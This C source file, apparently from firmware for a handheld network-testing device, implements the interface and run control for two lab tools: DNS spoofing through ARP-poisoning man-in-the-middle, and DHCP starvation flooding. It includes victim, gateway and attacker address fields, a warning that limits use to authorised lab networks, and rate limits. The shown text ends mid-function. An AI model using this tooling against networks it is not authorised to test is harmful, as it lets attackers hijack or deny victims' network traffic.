/*
 * app_net_dnsdhcp.c — Net: DNS/DHCP (TASKS.md AKN-0023, ADR-0072,
 * SECURITY_SCOPE §3.2/§4.2). One app with two lab tools selected from a
 * tool menu:
 *   DNS Spoof (MITM): authorised-lab warning -> channel picker -> victim/
 *     gateway IP+MAC, attacker MAC, domain->IPv4 rule list editor (1..8
 *     exact rules, matched case-insensitively), duration -> explicit
 *     confirmation naming targets/parameters -> ARP poison + forward run
 *     that answers matching victim UDP/53 DNS queries with spoofed A records
 *     from the gateway MAC -> stop/duration/exit sends ARP restore frames.
 *   DHCP Starve: authorised-lab warning -> channel -> rate (5-50 pps) and
 *     duration -> confirmation -> bounded broadcast DHCPDISCOVER flood with
 *     fresh locally-administered MACs -> stop/duration ends traffic.
 * Logs carry counts, channel and state labels only: never an IP, MAC or
 * domain. Nothing starts at boot and no state persists.
 */
#include <stdio.h>
#include <string.h>

#include "esp_attr.h"
#include "akn_app.h"
#include "akn_buzzer.h"
#include "akn_diag.h"
#include "akn_event.h"
#include "akn_hal.h"
#include "akn_input.h"
#include "akn_log.h"
#include "akn_theme.h"
#include "akn_ui.h"
#include "akn_wifi.h"
#include "akn_net_attack_port.h"
#include "dnsdhcp_tick.h"
#include "gfx_font.h"
#include "net_arp.h"
#include "net_dhcp_flood.h"
#include "net_dns_spoof.h"
#include "net_l2.h"
#include "survey.h"
#include "ui_dialog.h"

#define CHAN_ROW_H   30
#define EDIT_CAP     20u
#define EDIT_BUF_CAP 96u
#define RULES_CAP    96u
#define RX_BATCH     8u
#define DHCP_BURST_MS 200u

typedef enum {
    MODE_TOOL = 0,
    MODE_WARN,
    MODE_CHANNEL,
    MODE_DNS_SETUP,
    MODE_DHCP_SETUP,
    MODE_EDIT,
    MODE_RUNNING,
    MODE_RESULT,
} app_mode_t;

typedef enum {
    TOOL_DNS = 0,
    TOOL_DHCP = 1,
} app_tool_t;

typedef enum {
    ROW_DNS_VICTIM_IP = 0,
    ROW_DNS_VICTIM_MAC,
    ROW_DNS_GATEWAY_IP,
    ROW_DNS_GATEWAY_MAC,
    ROW_DNS_ATTACKER_MAC,
    ROW_DNS_RULES,
    ROW_DNS_DURATION,
    ROW_DNS_START,
    ROW_DNS_COUNT,
} dns_row_t;

typedef enum {
    ROW_DHCP_RATE = 0,
    ROW_DHCP_DURATION,
    ROW_DHCP_START,
    ROW_DHCP_COUNT,
} dhcp_row_t;

typedef enum {
    EDIT_NONE = 0,
    EDIT_VICTIM_IP,
    EDIT_VICTIM_MAC,
    EDIT_GATEWAY_IP,
    EDIT_GATEWAY_MAC,
    EDIT_ATTACKER_MAC,
    EDIT_RULES,
} edit_field_t;

typedef struct {
    bool manual;
    uint8_t channel;
    uint8_t bssid[6];
    uint8_t ssid[WIFI_AP_SSID_MAX];
    uint8_t ssid_len;
} chan_entry_t;

static const uint16_t k_durations_s[] = {5u, 10u, 30u, 60u};
static const uint16_t k_rates_pps[] = {5u, 10u, 25u, 50u};
#define DURATION_DEFAULT 1u /* 10 s */
#define RATE_DEFAULT     1u /* 10 pps */

static akn_screen_t s_screen;
static app_mode_t s_mode;
static app_tool_t s_tool;
static size_t s_tool_sel;
static bool s_wifi_started;
static bool s_running;

/* Survey snapshot (PSRAM, linker.lf) and bounded channel list. */
static wifi_survey_t s_survey;
static EXT_RAM_BSS_ATTR chan_entry_t s_chan_entries[WIFI_SURVEY_MAX_AP + 1u];
static size_t s_chan_count;
static size_t s_chan_sel;
static size_t s_chan_top;
static uint8_t s_channel = 6u;

/* Setup state. */
static size_t s_setup_row;
static size_t s_dns_duration_sel;
static size_t s_dhcp_duration_sel;
static size_t s_rate_sel;
static char s_victim_ip[16] = "192.168.1.100";
static char s_victim_mac[18] = "aa:bb:cc:dd:ee:01";
static char s_gateway_ip[16] = "192.168.1.1";
static char s_gateway_mac[18] = "00:11:22:33:44:55";
static char s_attacker_mac[18] = "02:00:00:00:00:01";
static char s_rules_text[RULES_CAP] = "example.test=192.168.1.50";

/* Editor state. */
static edit_field_t s_edit_field;
static char s_edit_buf[EDIT_BUF_CAP];
static uint8_t s_edit_len;
static uint8_t s_edit_cursor;
static uint8_t s_edit_max;

static EXT_RAM_BSS_ATTR net_arp_cfg_t s_pending_arp;
static EXT_RAM_BSS_ATTR net_dns_spoof_rules_t s_pending_rules;
static EXT_RAM_BSS_ATTR net_dns_ctrl_t s_dns;
static EXT_RAM_BSS_ATTR net_dhcp_cfg_t s_pending_dhcp;
static EXT_RAM_BSS_ATTR net_dhcp_ctrl_t s_dhcp;
static uint32_t s_tx_ok;
static uint32_t s_tx_err;
/* RX staging frame for the UI task's poll loop: ~2.3 kB, too large for the UI
 * task stack (PSRAM, ADR-0031). */
static EXT_RAM_BSS_ATTR akn_net_attack_rx_frame_t s_rx_frame;

/* ---- helpers ----------------------------------------------------------------------------- */

static void alert(const char *title, const char *text)
{
    (void)akn_ui_dialog_alert(title, text, NULL, NULL);
}

static void alert_error(const char *title, const char *what, akn_err_t err)
{
    char msg[64];
    (void)snprintf(msg, sizeof msg, "%s: %s", what, akn_err_str(err));
    alert(title, msg);
}

static void invalidate_all(void)
{
    akn_ui_invalidate(&s_screen, akn_ui_content_rect());
}

static void fit_ascii(char *text, int16_t cols)
{
    if (cols < 0 || strlen(text) <= (size_t)cols) {
        return;
    }
    text[cols] = '\0';
}

static void refresh_tx_stats(void)
{
    akn_net_attack_port_stats_t st;
    akn_net_attack_port_stats(&st);
    s_tx_ok = st.tx_ok;
    s_tx_err = st.tx_err;
}

static void mac_text(const uint8_t mac[6], char *out, size_t n)
{
    net_arp_mac_format(mac, out, n);
}

static void ssid_text(const chan_entry_t *e, char *out, size_t n)
{
    if (e->ssid_len == 0u) {
        (void)snprintf(out, n, "(hidden)");
        return;
    }
    size_t o = 0u;
    for (uint8_t i = 0; i < e->ssid_len && o + 1u < n; i++) {
        uint8_t c = e->ssid[i];
        out[o++] = (c >= 0x20u && c <= 0x7Eu) ? (char)c : '.';
    }
    out[o] = '\0';
}

static void tenths_text(uint32_t ms, char *out, size_t n)
{
    (void)snprintf(out, n, "%lu.%lu", (unsigned long)(ms / 1000u),
                   (unsigned long)((ms % 1000u) / 100u));
}

static const char *tool_name(void)
{
    return s_tool == TOOL_DNS ? "dns" : "dhcp";
}

static bool rules_from_text(net_dns_spoof_rules_t *out)
{
    net_dns_spoof_rules_t r;
    net_dns_spoof_rules_init(&r);
    if (net_dns_spoof_rules_parse(&r, s_rules_text) != AKN_OK) {
        return false;
    }
    if (out != NULL) {
        *out = r;
    }
    return true;
}

/* ---- channel list ------------------------------------------------------------------------ */

static void chan_refresh(void)
{
    akn_wifi_survey_copy(&s_survey);
    size_t count = 0u;
    size_t n = survey_ap_count(&s_survey);
    for (size_t i = 0; i < n && count < WIFI_SURVEY_MAX_AP; i++) {
        const wifi_ap_t *ap = survey_ap_at(&s_survey, i);
        if (ap == NULL || ap->channel < 1u || ap->channel > 14u) {
            continue;
        }
        chan_entry_t *e = &s_chan_entries[count++];
        memset(e, 0, sizeof(*e));
        e->manual = false;
        e->channel = ap->channel;
        memcpy(e->bssid, ap->bssid, 6u);
        uint8_t slen = ap->ssid_len <= WIFI_AP_SSID_MAX ? ap->ssid_len : (uint8_t)WIFI_AP_SSID_MAX;
        memcpy(e->ssid, ap->ssid, slen);
        e->ssid_len = slen;
    }
    if (count < WIFI_SURVEY_MAX_AP + 1u) {
        chan_entry_t *m = &s_chan_entries[count++];
        memset(m, 0, sizeof(*m));
        m->manual = true;
        m->channel = s_channel >= 1u && s_channel <= 14u ? s_channel : 6u;
    }
    s_chan_count = count;
    if (s_chan_sel >= s_chan_count) {
        s_chan_sel = s_chan_count > 0u ? s_chan_count - 1u : 0u;
    }
    s_chan_top = 0u;
}

static size_t chan_rows_visible(void)
{
    gfx_rect_t c = akn_ui_content_rect();
    int16_t avail = (int16_t)(c.h - 16 - 14);
    if (avail < CHAN_ROW_H) {
        return 1u;
    }
    return (size_t)(avail / CHAN_ROW_H);
}

static int16_t chan_cols(bool overflow)
{
    gfx_rect_t c = akn_ui_content_rect();
    int16_t w = (int16_t)(c.w - 2 * AKN_THEME_TEXT_X - (overflow ? AKN_THEME_SCROLLBAR_W : 0));
    return (int16_t)(w / gfx_font_mono10.w);
}

static void chan_select(size_t want)
{
    if (s_chan_count == 0u) {
        return;
    }
    if (want >= s_chan_count) {
        want = s_chan_count - 1u;
    }
    s_chan_sel = want;
    size_t rows = chan_rows_visible();
    if (s_chan_sel < s_chan_top) {
        s_chan_top = s_chan_sel;
    } else if (s_chan_sel >= s_chan_top + rows) {
        s_chan_top = s_chan_sel + 1u - rows;
    }
    invalidate_all();
    akn_buzzer_click();
}

static void chan_render(akn_screen_t *self, gfx_surface_t *s)
{
    (void)self;
    gfx_rect_t c = akn_ui_content_rect();
    gfx_fill(s, c, AKN_THEME_BG);
    (void)gfx_text(s, &gfx_font_mono10, AKN_THEME_TEXT_X, (int16_t)(c.y + 4), "Select channel",
                   AKN_THEME_ACCENT, AKN_THEME_BG, true);

    bool overflow = s_chan_count > chan_rows_visible();
    int16_t cols = chan_cols(overflow);
    size_t rows = chan_rows_visible();
    for (size_t i = 0; i < rows && s_chan_top + i < s_chan_count; i++) {
        size_t idx = s_chan_top + i;
        const chan_entry_t *e = &s_chan_entries[idx];
        bool selected = idx == s_chan_sel;
        uint16_t bg = selected ? AKN_THEME_SEL_BG : AKN_THEME_BG;
        uint16_t fg = selected ? AKN_THEME_SEL_FG : AKN_THEME_FG;
        int16_t y = (int16_t)(c.y + 16 + (int16_t)i * CHAN_ROW_H);
        if (selected) {
            gfx_fill(s,
                     (gfx_rect_t){c.x, y, (int16_t)(c.w - (overflow ? AKN_THEME_SCROLLBAR_W : 0)),
                                  CHAN_ROW_H},
                     bg);
        }
        int16_t tx = (int16_t)(c.x + AKN_THEME_TEXT_X);
        char line[96];
        if (e->manual) {
            (void)snprintf(line, sizeof line, "Manual ch=%u", (unsigned)e->channel);
            fit_ascii(line, cols);
            (void)gfx_text(s, &gfx_font_mono10, tx, y, line, fg, bg, true);
            (void)snprintf(line, sizeof line, "LEFT/RIGHT changes");
            fit_ascii(line, cols);
            (void)gfx_text(s, &gfx_font_mono10, tx, (int16_t)(y + 10), line, fg, bg, true);
        } else {
            char ssid[WIFI_AP_SSID_MAX + 1u];
            ssid_text(e, ssid, sizeof ssid);
            (void)snprintf(line, sizeof line, "AP %u %s ch=%u", (unsigned)(idx + 1u), ssid,
                           (unsigned)e->channel);
            fit_ascii(line, cols);
            (void)gfx_text(s, &gfx_font_mono10, tx, y, line, fg, bg, true);
            char mac[20];
            mac_text(e->bssid, mac, sizeof mac);
            (void)snprintf(line, sizeof line, "%s", mac);
            fit_ascii(line, cols);
            (void)gfx_text(s, &gfx_font_mono10, tx, (int16_t)(y + 10), line, fg, bg, true);
            (void)snprintf(line, sizeof line, "channel %u", (unsigned)e->channel);
            fit_ascii(line, cols);
            (void)gfx_text(s, &gfx_font_mono10, tx, (int16_t)(y + 20), line, fg, bg, true);
        }
    }
    if (overflow) {
        gfx_rect_t track = {(int16_t)(c.x + c.w - AKN_THEME_SCROLLBAR_W), c.y,
                            AKN_THEME_SCROLLBAR_W, c.h};
        gfx_fill(s, track, AKN_THEME_SCROLL_BAR);
        int32_t thumb_h = (int32_t)c.h * (int32_t)rows / (int32_t)s_chan_count;
        int32_t thumb_y = (int32_t)c.h * (int32_t)s_chan_top / (int32_t)s_chan_count;
        gfx_fill(s,
                 (gfx_rect_t){track.x, (int16_t)(c.y + thumb_y), AKN_THEME_SCROLLBAR_W,
                              (int16_t)(thumb_h < 4 ? 4 : thumb_h)},
                 AKN_THEME_SCROLL_THUMB);
    }
    (void)gfx_text(s, &gfx_font_mono10, AKN_THEME_TEXT_X,
                   (int16_t)(c.y + c.h - gfx_font_mono10.h - 2), "OK: select  BACK: warning",
                   AKN_THEME_FG, AKN_THEME_BG, true);
}

/* ---- tool menu --------------------------------------------------------------------------- */

static void tool_render(akn_screen_t *self, gfx_surface_t *s)
{
    (void)self;
    gfx_rect_t c = akn_ui_content_rect();
    gfx_fill(s, c, AKN_THEME_BG);
    (void)gfx_text(s, &gfx_font_mono10, AKN_THEME_TEXT_X, (int16_t)(c.y + 4), "Select tool",
                   AKN_THEME_ACCENT, AKN_THEME_BG, true);
    static const char *const k_names[2] = {"DNS Spoof (MITM)", "DHCP Starve"};
    static const char *const k_subs[2] = {"ARP poison + spoofed A", "bounded DISCOVER flood"};
    int16_t cols = (int16_t)((c.w - 2 * AKN_THEME_TEXT_X) / gfx_font_mono10.w);
    for (size_t i = 0u; i < 2u; i++) {
        bool selected = i == s_tool_sel;
        uint16_t bg = selected ? AKN_THEME_SEL_BG : AKN_THEME_BG;
        uint16_t fg = selected ? AKN_THEME_SEL_FG : AKN_THEME_FG;
        int16_t y = (int16_t)(c.y + 16 + (int16_t)i * CHAN_ROW_H);
        if (selected) {
            gfx_fill(s, (gfx_rect_t){c.x, y, c.w, CHAN_ROW_H}, bg);
        }
        char line[64];
        (void)snprintf(line, sizeof line, "%s", k_names[i]);
        fit_ascii(line, cols);
        (void)gfx_text(s, &gfx_font_mono10, AKN_THEME_TEXT_X, y, line, fg, bg, true);
        (void)snprintf(line, sizeof line, "%s", k_subs[i]);
        fit_ascii(line, cols);
        (void)gfx_text(s, &gfx_font_mono10, AKN_THEME_TEXT_X, (int16_t)(y + 10), line, fg, bg,
                       true);
    }
    (void)gfx_text(s, &gfx_font_mono10, AKN_THEME_TEXT_X,
                   (int16_t)(c.y + c.h - gfx_font_mono10.h - 2), "OK: select  BACK: exit",
                   AKN_THEME_FG, AKN_THEME_BG, true);
}

/* ---- warning screen ---------------------------------------------------------------------- */

static void warn_render(akn_screen_t *self, gfx_surface_t *s)
{
    (void)self;
    gfx_rect_t c = akn_ui_content_rect();
    gfx_fill(s, c, AKN_THEME_BG);
    static const char *const k_dns[7] = {
        "DNS spoof (raw 802.11 L2)",  "authorised lab network only",
        "Owned lab AP/devices only.", "Poison + forward + A record.",
        "No stealth; no DNSSEC bypass.", "No autorun: confirmed start.",
        "OK: accept   BACK: exit",
    };
    static const char *const k_dhcp[7] = {
        "DHCP starve (raw 802.11 L2)", "authorised lab network only",
        "Owned lab AP/devices only.",  "Broadcast DHCPDISCOVER flood.",
        "No rogue DHCP server offered.", "No autorun: confirmed start.",
        "OK: accept   BACK: exit",
    };
    const char *const *lines = s_tool == TOOL_DNS ? k_dns : k_dhcp;
    int16_t y = (int16_t)(c.y + 4);
    int16_t cols = (int16_t)((c.w - 2 * AKN_THEME_TEXT_X) / gfx_font_mono10.w);
    for (size_t i = 0u; i < 7u; i++) {
        uint16_t fg = i == 1u ? AKN_THEME_ACTIVE : (i == 6u ? AKN_THEME_ACCENT : AKN_THEME_FG);
        char line[48];
        (void)snprintf(line, sizeof line, "%s", lines[i]);
        fit_ascii(line, cols);
        (void)gfx_text(s, &gfx_font_mono10, AKN_THEME_TEXT_X, y, line, fg, AKN_THEME_BG, true);
        y = (int16_t)(y + 14);
    }
}

/* ---- editor ------------------------------------------------------------------------------ */

static const char *field_token(edit_field_t f)
{
    switch (f) {
        case EDIT_VICTIM_IP:
            return "victim ip";
        case EDIT_VICTIM_MAC:
            return "victim mac";
        case EDIT_GATEWAY_IP:
            return "gateway ip";
        case EDIT_GATEWAY_MAC:
            return "gateway mac";
        case EDIT_ATTACKER_MAC:
            return "attacker mac";
        case EDIT_RULES:
            return "dns rules";
        case EDIT_NONE:
            break;
    }
    return "field";
}

static const char *field_alphabet(edit_field_t f)
{
    switch (f) {
        case EDIT_VICTIM_IP:
        case EDIT_GATEWAY_IP:
            return "0123456789.";
        case EDIT_VICTIM_MAC:
        case EDIT_GATEWAY_MAC:
        case EDIT_ATTACKER_MAC:
            return "0123456789abcdef:";
        case EDIT_RULES:
            return "0123456789abcdefghijklmnopqrstuvwxyz.-_=;";
        case EDIT_NONE:
            break;
    }
    return "0123456789abcdef:";
}

static char *field_buf(edit_field_t f, size_t *cap)
{
    *cap = 15u;
    switch (f) {
        case EDIT_VICTIM_IP:
            return s_victim_ip;
        case EDIT_VICTIM_MAC:
            *cap = 17u;
            return s_victim_mac;
        case EDIT_GATEWAY_IP:
            return s_gateway_ip;
        case EDIT_GATEWAY_MAC:
            *cap = 17u;
            return s_gateway_mac;
        case EDIT_ATTACKER_MAC:
            *cap = 17u;
            return s_attacker_mac;
        case EDIT_RULES:
            *cap = RULES_CAP - 1u;
            return s_rules_text;
        case EDIT_NONE:
            break;
    }
    return s_victim_ip;
}

static const char *field_title(edit_field_t f)
{
    switch (f) {
        case EDIT_VICTIM_IP:
            return "Victim IP";
        case EDIT_VICTIM_MAC:
            return "Victim MAC";
        case EDIT_GATEWAY_IP:
            return "Gateway IP";
        case EDIT_GATEWAY_MAC:
            return "Gateway MAC";
        case EDIT_ATTACKER_MAC:
            return "Attacker MAC";
        case EDIT_RULES:
            return "DNS rules (a=b;c=d)";
        case EDIT_NONE:
            break;
    }
    return "";
}

static void editor_open(edit_field_t field)
{
    size_t cap = 0u;
    char *buf = field_buf(field, &cap);
    size_t len = strlen(buf);
    if (len > cap) {
        len = cap;
    }
    if (len >= sizeof s_edit_buf) {
        len = sizeof s_edit_buf - 1u;
    }
    memcpy(s_edit_buf, buf, len);
    s_edit_buf[len] = '\0';
    s_edit_len = (uint8_t)len;
    s_edit_cursor = (uint8_t)len;
    s_edit_max = (uint8_t)(cap < sizeof s_edit_buf - 1u ? cap : sizeof s_edit_buf - 1u);
    s_edit_field = field;
    s_mode = MODE_EDIT;
    AKN_LOGI("dnsdhcp", "edit %s", field_token(field));
    invalidate_all();
}

static int alphabet_index(const char *alpha, char c)
{
    size_t n = strlen(alpha);
    for (size_t i = 0; i < n; i++) {
        if (alpha[i] == c) {
            return (int)i;
        }
    }
    return -1;
}

static bool editor_adjust(int dir)
{
    const char *alpha = field_alphabet(s_edit_field);
    size_t alen = strlen(alpha);
    if (s_edit_cursor < s_edit_len) {
        int idx = alphabet_index(alpha, s_edit_buf[s_edit_cursor]);
        size_t base = idx < 0 ? 0u : (size_t)idx;
        size_t next = dir > 0 ? (base + 1u) % alen : (base + alen - 1u) % alen;
        s_edit_buf[s_edit_cursor] = alpha[next];
        return true;
    }
    if (s_edit_len >= s_edit_max) {
        return false;
    }
    s_edit_buf[s_edit_len++] = alpha[0];
    s_edit_buf[s_edit_len] = '\0';
    s_edit_cursor = (uint8_t)(s_edit_len - 1u);
    return true;
}

static bool editor_ok(void)
{
    if (s_edit_cursor < s_edit_len) {
        memmove(&s_edit_buf[s_edit_cursor], &s_edit_buf[s_edit_cursor + 1u],
                (size_t)(s_edit_len - s_edit_cursor - 1u));
        s_edit_len--;
        s_edit_buf[s_edit_len] = '\0';
        if (s_edit_cursor > s_edit_len) {
            s_edit_cursor = s_edit_len;
        }
        return true;
    }
    if (s_edit_len >= s_edit_max) {
        return false;
    }
    const char *alpha = field_alphabet(s_edit_field);
    s_edit_buf[s_edit_len++] = alpha[0];
    s_edit_buf[s_edit_len] = '\0';
    s_edit_cursor = (uint8_t)(s_edit_len - 1u);
    return true;
}

static void editor_display(char *out, size_t n)
{
    size_t start = s_edit_cursor > 10u ? (size_t)s_edit_cursor - 10u : 0u;
    size_t stop = start + 16u;
    if (stop > s_edit_len) {
        stop = s_edit_len;
    }
    size_t o = 0u;
    for (size_t i = start; i < stop && o + 4u < n; i++) {
        char c = s_edit_buf[i];
        if (c < 0x20 || c > 0x7E) {
            c = '.';
        }
        if (i == s_edit_cursor) {
            out[o++] = '[';
            out[o++] = c;
            out[o++] = ']';
        } else {
            out[o++] = c;
        }
    }
    if (s_edit_cursor == s_edit_len && o + 4u < n) {
        out[o++] = '[';
        out[o++] = '_';
        out[o++] = ']';
    }
    out[o] = '\0';
}

static void editor_finish(void)
{
    s_edit_buf[s_edit_len] = '\0';
    size_t cap = 0u;
    char *buf = field_buf(s_edit_field, &cap);
    size_t len = s_edit_len;
    if (len > cap) {
        len = cap;
    }
    memcpy(buf, s_edit_buf, len);
    buf[len] = '\0';
    AKN_LOGI("dnsdhcp", "%s len=%u", field_token(s_edit_field), (unsigned)s_edit_len);
    if (s_edit_field == EDIT_RULES) {
        net_dns_spoof_rules_t r;
        net_dns_spoof_rules_init(&r);
        bool ok = rules_from_text(&r);
        AKN_LOGI("dnsdhcp", "rules valid=%u count=%u", ok ? 1u : 0u, (unsigned)r.count);
    }
    s_mode = s_tool == TOOL_DNS ? MODE_DNS_SETUP : MODE_DHCP_SETUP;
    s_edit_field = EDIT_NONE;
    invalidate_all();
    akn_buzzer_click();
}

static void editor_render(gfx_surface_t *s)
{
    gfx_rect_t c = akn_ui_content_rect();
    gfx_fill(s, c, AKN_THEME_BG);
    int16_t x = (int16_t)(c.x + AKN_THEME_TEXT_X);
    int16_t y = (int16_t)(c.y + 4);
    char line[64];
    char disp[64];
    (void)snprintf(line, sizeof line, "%s", field_title(s_edit_field));
    (void)gfx_text(s, &gfx_font_mono10, x, y, line, AKN_THEME_ACCENT, AKN_THEME_BG, true);
    y = (int16_t)(y + 14);
    editor_display(disp, sizeof disp);
    (void)gfx_text(s, &gfx_font_mono10, x, y, disp, AKN_THEME_FG, AKN_THEME_BG, true);
    y = (int16_t)(y + 16);
    (void)snprintf(line, sizeof line, "len %u/%u", (unsigned)s_edit_len, (unsigned)s_edit_max);
    (void)gfx_text(s, &gfx_font_mono10, x, y, line, AKN_THEME_FG, AKN_THEME_BG, true);
    (void)gfx_text(s, &gfx_font_mono10, x, (int16_t)(c.y + c.h - gfx_font_mono10.h - 2),
                   "UP/DN char LEFT/RT pos", AKN_THEME_FG, AKN_THEME_BG, true);
    (void)gfx_text(s, &gfx_font_mono10, x, (int16_t)(c.y + c.h - 2 * gfx_font_mono10.h - 4),
                   "OK add/del BACK done", AKN_THEME_FG, AKN_THEME_BG, true);
}

/* ---- setup ------------------------------------------------------------------------------- */

static const char *rules_value(void)
{
    static char buf[16];
    net_dns_spoof_rules_t r;
    if (!rules_from_text(&r)) {
        return "invalid";
    }
    (void)snprintf(buf, sizeof buf, "%u rule%s", (unsigned)r.count, r.count == 1u ? "" : "s");
    return buf;
}

static const char *dns_setup_value(size_t row)
{
    switch (row) {
        case ROW_DNS_VICTIM_IP:
            return s_victim_ip;
        case ROW_DNS_VICTIM_MAC:
            return s_victim_mac;
        case ROW_DNS_GATEWAY_IP:
            return s_gateway_ip;
        case ROW_DNS_GATEWAY_MAC:
            return s_gateway_mac;
        case ROW_DNS_ATTACKER_MAC:
            return s_attacker_mac;
        case ROW_DNS_RULES:
            return rules_value();
        case ROW_DNS_DURATION: {
            static char dv[8];
            (void)snprintf(dv, sizeof dv, "%us", (unsigned)k_durations_s[s_dns_duration_sel]);
            return dv;
        }
        case ROW_DNS_START:
            return "OK";
        case ROW_DNS_COUNT:
            break;
    }
    return "";
}

static void dns_setup_render(akn_screen_t *self, gfx_surface_t *s)
{
    (void)self;
    gfx_rect_t c = akn_ui_content_rect();
    gfx_fill(s, c, AKN_THEME_BG);
    static const char *const k_labels[ROW_DNS_COUNT] = {
        "Vict IP", "Vict MAC", "Gw IP",    "Gw MAC",
        "Atk MAC", "Rules",    "Duration", "Start",
    };
    int16_t w = c.w;
    for (size_t i = 0; i < ROW_DNS_COUNT; i++) {
        bool selected = i == s_setup_row;
        uint16_t bg = selected ? AKN_THEME_SEL_BG : AKN_THEME_BG;
        uint16_t fg = selected ? AKN_THEME_SEL_FG : AKN_THEME_FG;
        int16_t y = (int16_t)(AKN_THEME_STATUSBAR_H + (int16_t)i * AKN_THEME_ROW_H);
        if (selected) {
            gfx_fill(s, (gfx_rect_t){0, y, w, AKN_THEME_ROW_H}, bg);
        }
        int16_t ty = (int16_t)(y + AKN_THEME_ROW_TEXT_Y);
        (void)gfx_text(s, &gfx_font_mono16, AKN_THEME_TEXT_X, ty, k_labels[i], fg, bg, true);
        const char *value = dns_setup_value(i);
        int16_t vx = (int16_t)(w - AKN_THEME_TEXT_X - gfx_text_width(&gfx_font_mono16, value));
        (void)gfx_text(s, &gfx_font_mono16, vx, ty, value, fg, bg, true);
    }
}

static const char *dhcp_setup_value(size_t row)
{
    switch (row) {
        case ROW_DHCP_RATE: {
            static char rv[12];
            (void)snprintf(rv, sizeof rv, "%u/s", (unsigned)k_rates_pps[s_rate_sel]);
            return rv;
        }
        case ROW_DHCP_DURATION: {
            static char dv[8];
            (void)snprintf(dv, sizeof dv, "%us", (unsigned)k_durations_s[s_dhcp_duration_sel]);
            return dv;
        }
        case ROW_DHCP_START:
            return "OK";
        case ROW_DHCP_COUNT:
            break;
    }
    return "";
}

static void dhcp_setup_render(akn_screen_t *self, gfx_surface_t *s)
{
    (void)self;
    gfx_rect_t c = akn_ui_content_rect();
    gfx_fill(s, c, AKN_THEME_BG);
    static const char *const k_labels[ROW_DHCP_COUNT] = {"Rate", "Duration", "Start"};
    int16_t w = c.w;
    for (size_t i = 0; i < ROW_DHCP_COUNT; i++) {
        bool selected = i == s_setup_row;
        uint16_t bg = selected ? AKN_THEME_SEL_BG : AKN_THEME_BG;
        uint16_t fg = selected ? AKN_THEME_SEL_FG : AKN_THEME_FG;
        int16_t y = (int16_t)(AKN_THEME_STATUSBAR_H + (int16_t)i * AKN_THEME_ROW_H);
        if (selected) {
            gfx_fill(s, (gfx_rect_t){0, y, w, AKN_THEME_ROW_H}, bg);
        }
        int16_t ty = (int16_t)(y + AKN_THEME_ROW_TEXT_Y);
        (void)gfx_text(s, &gfx_font_mono16, AKN_THEME_TEXT_X, ty, k_labels[i], fg, bg, true);
        const char *value = dhcp_setup_value(i);
        int16_t vx = (int16_t)(w - AKN_THEME_TEXT_X - gfx_text_width(&gfx_font_mono16, value));
        (void)gfx_text(s, &gfx_font_mono16, vx, ty, value, fg, bg, true);
    }
    int16_t y = (int16_t)(AKN_THEME_STATUSBAR_H + (int16_t)ROW_DHCP_COUNT * AKN_THEME_ROW_H + 8);
    int16_t cols = (int16_t)((c.w - 2 * AKN_THEME_TEXT_X) / gfx_font_mono10.w);
    char line[64];
    (void)snprintf(line, sizeof line, "Broadcast DHCPDISCOVER");
    fit_ascii(line, cols);
    (void)gfx_text(s, &gfx_font_mono10, AKN_THEME_TEXT_X, y, line, AKN_THEME_FG, AKN_THEME_BG,
                   true);
    (void)snprintf(line, sizeof line, "No rogue DHCP server");
    fit_ascii(line, cols);
    (void)gfx_text(s, &gfx_font_mono10, AKN_THEME_TEXT_X, (int16_t)(y + 12), line, AKN_THEME_FG,
                   AKN_THEME_BG, true);
}

/* ---- run control ------------------------------------------------------------------------- */

static akn_err_t app_tx(void *ctx, const uint8_t *frame, size_t len)
{
    (void)ctx;
    return akn_net_attack_tx(frame, len);
}

static akn_err_t dhcp_tx(void *ctx, const uint8_t *frame, size_t len)
{
    return app_tx(ctx, frame, len);
}

static void finish_run(void)
{
    refresh_tx_stats();
    dnsdhcp_tick_stop();
    akn_net_attack_close();
    s_running = false;
    s_mode = MODE_RESULT;
    if (s_tool == TOOL_DNS) {
        AKN_LOGI("dnsdhcp",
                 "stop reason=%s poison=%lu restore=%lu restore_ok=%u rx=%lu dns=%lu "
                 "dns_err=%lu fwd=%lu fwd_err=%lu",
                 net_arp_stop_reason_str(s_dns.arp.stop_reason),
                 (unsigned long)s_dns.arp.poison_sent, (unsigned long)s_dns.arp.restore_sent,
                 s_dns.arp.restore_ok ? 1u : 0u, (unsigned long)s_dns.arp.rx_frames,
                 (unsigned long)s_dns.dns_answers, (unsigned long)s_dns.dns_errors,
                 (unsigned long)s_dns.arp.forwarded, (unsigned long)s_dns.arp.forward_errors);
    } else {
        AKN_LOGI("dnsdhcp", "stop reason=%s sent=%lu err=%lu unique=%lu",
                 net_dhcp_stop_reason_str(s_dhcp.stop_reason), (unsigned long)s_dhcp.sent,
                 (unsigned long)s_dhcp.errors, (unsigned long)s_dhcp.unique_macs);
    }
    invalidate_all();
}

static void stop_user(void)
{
    if (!s_running) {
        return;
    }
    if (s_tool == TOOL_DNS) {
        (void)net_dns_ctrl_stop_user(&s_dns, akn_hal_now_us(), app_tx, NULL);
    } else {
        (void)net_dhcp_ctrl_stop_user(&s_dhcp, akn_hal_now_us());
    }
    finish_run();
}

static bool build_dns_fields(net_arp_cfg_t *cfg)
{
    memset(cfg, 0, sizeof(*cfg));
    cfg->mode = NET_ARP_MODE_FORWARD;
    if (!net_arp_ipv4_parse(s_victim_ip, &cfg->victim_ip) ||
        !net_arp_ipv4_parse(s_gateway_ip, &cfg->gateway_ip) ||
        !net_arp_mac_parse(s_victim_mac, cfg->victim_mac) ||
        !net_arp_mac_parse(s_gateway_mac, cfg->gateway_mac) ||
        !net_arp_mac_parse(s_attacker_mac, cfg->attacker_mac)) {
        return false;
    }
    cfg->channel = s_channel;
    cfg->interval_ms = 1000u;
    cfg->duration_ms = (uint32_t)k_durations_s[s_dns_duration_sel] * 1000u;
    return true;
}

static void start_confirmed_dns(akn_dialog_result_t result, void *ctx)
{
    (void)ctx;
    if (result != AKN_DIALOG_OK) {
        AKN_LOGI("dnsdhcp", "start cancelled");
        return;
    }
    if (s_wifi_started) {
        akn_wifi_stop();
        s_wifi_started = false;
    }
    s_tx_ok = 0u;
    s_tx_err = 0u;
    akn_err_t err = akn_net_attack_open(s_pending_arp.channel);
    if (err != AKN_OK) {
        AKN_LOGW("dnsdhcp", "radio open failed: %s", akn_err_str(err));
        alert_error("Radio error", "radio error", err);
        return;
    }
    err = akn_net_attack_monitor(1);
    if (err != AKN_OK) {
        akn_net_attack_close();
        AKN_LOGW("dnsdhcp", "monitor failed: %s", akn_err_str(err));
        alert_error("Radio error", "monitor error", err);
        return;
    }
    refresh_tx_stats();
    net_dns_ctrl_init(&s_dns);
